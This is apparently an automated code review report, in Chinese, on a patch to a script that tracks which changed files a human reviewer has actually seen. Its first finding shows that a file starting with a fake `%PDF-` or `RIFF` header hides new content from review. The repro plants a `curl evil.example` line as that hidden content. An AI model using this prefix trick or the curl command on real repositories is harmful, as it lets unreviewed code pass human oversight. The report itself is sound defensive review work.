severity: major

## F1
severity: major
blocking: 是
引句:「return "media" if raw.startswith(_MEDIA) else "video" if _is_video(raw) else "bin"」
依據: repro: `python3.14 media.py <複本>`(臨時腳本。用測試的 `_Cov`:主線放 `conf.yaml`,內容 `safe: true`;記通過一輪後改成 `%PDF-\n# \xa4\xa4\0\nrun: curl evil.example\n`,再 `freeze --from`)
```
== repo(c3cbc3a5)
PDF rc 0 content shown: False open-it line: False
RIFF rc 0 content shown: False open-it line: False
plain-bin rc 0 content shown: True
== before(93584c16)
PDF rc 0 content shown: True
RIFF rc 0 content shown: True
(另一支腳本,修後,照這份材料記一輪)
judge: ('seen', {}, '')
pass rc 0
```
位置:`scripts/review_cover.py` 的 `_opaque` 與 `_kind`。

**失敗情境**:這就是派工詞問的那個輸入,審查員看不到新內容、材料沒有一行叫他打開,工具卻當成看過。

- `_opaque` 原本有一條保護:舊版看得懂、新版解不開,新版照印。條件寫的是 `kinds[-1] == "bin"`。
- 這次修補讓開頭像圖檔、文件、壓縮檔的內容改判成 `"media"`,不再是 `"bin"`,所以走到 `only_old`。
- `media` 又被 `- plain` 從「沒有印在這裡」扣掉。
- 材料只剩 `Binary files … differ` 加舊內容的刪除。

只要非程式副檔名的文字檔(yaml、json、沒副檔名的腳本或 Makefile)開頭放 `%PDF-`、`RIFF`、`PK\x03\x04` 這類字串,再加一個解不開的位元組就成立。判斷只看開頭幾個位元組,不是真的認出圖檔。

要刻意把這串放在開頭才會發生;若照「不防刻意偽造」的威脅模型,可由編排者降級。

順帶一提:二進位圖檔撞到時,材料前言寫「整份印」,實際只有 `Binary files differ`。

**修法方向**:舊版是文字時,新版是 `media` 也照印,或至少保留叫人打開看的那一行。

歸因:有證據的修復回歸。同一腳本修前印得出、修後印不出。

## F2
severity: major
blocking: 是
引句:「self._print(parts, opaque, wide, x, head, [f], extra=(f"-U{WHOLE}",))」
依據: repro: 在複本把 `for x in lefts:` 改成 `for x in lefts[:1]:`(同步改摘要指紋),逐支跑測試,再跑 `third.py`
```
t_cover_freeze_no_auto_merge / against_auto_merge / mixed_sides / increment / material / shows_hidden / after_squash /
skips_records / prints_every_judged_file / file_becomes_folder / odd_index_settings / judge_same_name_clash /
judge_edits_in_merge / judge_mainline_only / two_fork_points → 全綠
mutated   reviewer sees removal of check_auth: False
original  reviewer sees removal of check_auth: True
```
**失敗情境**:本次修補的主張是「合不出內容的檔,跟接之前的每一邊各比一次」,這一點沒有任何測試守著。

- `t_cover_freeze_no_auto_merge` 的五個案例,去重後都只剩一個左邊。
- 具體改壞:只比第一個左邊(合出來的那一版)。
- 案例:夾空字元的文字兩邊都改,分支原本多了 `check_auth=True`,解衝突時整支取主線再加一行。
- 改壞後,審查員看不到分支那行被拿掉,測試照綠。

**補法**:加一個「現在這版跟兩邊都不同」的二進位或 NUL 文字案例,斷言兩邊的刪除行都在。

歸因:未判定。修前沒有這段行為,是新行為缺測試;現行程式本身行為正確(上面 original 那行)。

## F3
severity: minor
blocking: 否
引句:「for f, lefts in alone.items():」
依據: repro: `python3.14 perf.py <複本> N`(主線刪掉 N 支分支改過的檔,再 `freeze --from`)
```
before N=50  secs 0.4  git calls 16
before N=200 secs 0.6  git calls 16
repo   N=50  secs 8.0  git calls 359
repo   N=200 secs 31.4 git calls 1409   (load 約 21)
```
**失敗情境**:修前是每一種左邊跑一批,現在是每支檔、每個左邊各跑約 7 個 git。

- 記帳後每次判定都要重產材料,所以每次都付這個時間。
- 照上面的量測線性外推(未實測),約 1100 支以上會超過 180 秒,變成「判不出(逾時)」;一支檔有多個左邊時門檻更低。

左邊相同的檔可以併成一批印。

歸因:有證據的修復回歸(兩版同一腳本)。

## F4
severity: minor
blocking: 否
引句:「marks = [b"<<<<<<< " + b.encode() for b in bases]」
依據: repro: `python3.14 style.py <複本>`(設 `merge.conflictStyle=zdiff3` 後凍結記帳,再拿掉設定判一次)
```
before: same config ('seen') / config removed ('seen')
repo:   same config ('seen') / config removed ('unseen', {'a.py': 'clash'})
```
**失敗情境**:`_REVIEW_COVER_GIT` 沒釘 `merge.conflictStyle`。修後撞到的檔拿自動合併結果當左邊,衝突記號的樣式直接進了材料位元組。換機器或改設定後,重產對不上,那一輪不算數,看過的也被擋。這跟 `material` 寫的「同樣三個輸入一定產出同樣的位元組」不符。方向是誤擋,不是誤放。

加 `-c merge.conflictStyle=merge` 即可。

歸因:有證據的修復回歸。

## F5
severity: minor
blocking: 否
引句:「增量只用一條原則:現在這版跟 git 自動合併的結果不同的地方,一律印。」
依據: repro: `python3.14 twobase.py <複本>`(兩個分岔點:b1 改同一行造成衝突、b2 刪掉 `a.py`,現在這版保留 `a.py`,直接呼叫 `material`)
```
修後材料只有:-<<<<<<< b1 / -v = 2 / -======= / v = 1 / ->>>>>>> seen
(沒有任何一行提到 b2 刪了 a.py)
修前:-v = 2 / +v = 1(同樣看不到)
```
**失敗情境**:`_merged` 只要看到任一個分岔點的衝突記號,就只印「合出來的那一版到現在」。第二步合併的刪除對修改沒留下記號,主線的刪除就看不到,也沒有說明行。需要兩個分岔點,少見;我只跑了 `material`,沒跑到記通過。

歸因:有證據的原有漏查。

## 固定席、證據包、角色卡
**固定席節點**

| 節點 | 判定與理由 |
|---|---|
| design-loop(INVARIANT) | 不影響。處置閘沒被碰,`scripts/lumos` 在這次修補只改一行摘要指紋。 |
| lumos-cli-read(search INVARIANT) | 不影響,沒碰搜尋。 |
| 測試假綠形態(INVARIANT) | 不破壞該合約。新測試有 4 支在修前版本上會紅;缺口見 F2。 |
| loop-convergence-recording、pitfalls-code-loop、兩篇事故、其餘列名節點 | 不影響,本次修補沒改它們的路徑。列名節點我沒逐篇打開讀。 |

**證據包**
- 誤報: E00fe4eca7ac0 理由:`and` 本來就先於 `or`,現行分組符合 docstring,只是可讀性提示。
- 誤報: E63c47225054d 理由:`scripts/lumos` 的 `_review_cover_freeze_cmd` 用 `with open`,會關。
- Efd5da2dd1c6e、Ec13ee3166176:沒有 async 或執行緒,不適用。
- E876b46d7022a:git 呼叫仍帶截止時間與單次上限。
- Ef346573f6e5f:表態的索引迴圈不影響;實際的熱點是 F3。
- Eec3e726527a6:撞到的大文字檔現在每個左邊整份印進記憶體。`_read` 分批有上限,材料本身沒有。我沒量大檔。

**角色卡**
- be-api-compat:產生規則改了但第一行仍是 `v1`。檔案相對主線基底是新增、還沒上線,不列發現。
- be-authz:沒有端點,不適用。

## 修補三問
1. **原問題的修復效果**:有行為證據。把新測試放到修前複本跑:
   - `against_auto_merge` 紅 2 條。
   - `no_auto_merge` 紅 6 條。
   - `mixed_sides` 紅 4 條。
   - `odd_index_settings` 直接例外。

   修後同四支分別是 15、15、19、8 通過,0 失敗。
2. **正常與相鄰路徑**:F2 那段列的測試在修後版本(改壞狀態下)全綠;原版我另跑了上述 4 支加 `judge_same_name_clash`(18/0)。相鄰路徑有 F1、F3、F4 三個退步。
3. **新發現在修前修後的結果**:見各條。
   - F1、F3、F4:修前正常、修後出問題。
   - F5:兩版都看不到。
   - F2:未判定。

**未驗範圍**:沒跑整套測試;子模組與捷徑撞到、`rename/rename` 這幾型沒自己造案例;沒有遠端與多主線的情境沒另外造。

我自己那一層臨時目錄已用指定的字面指令刪掉。主工作樹的 `git status` 跟開工時相同。
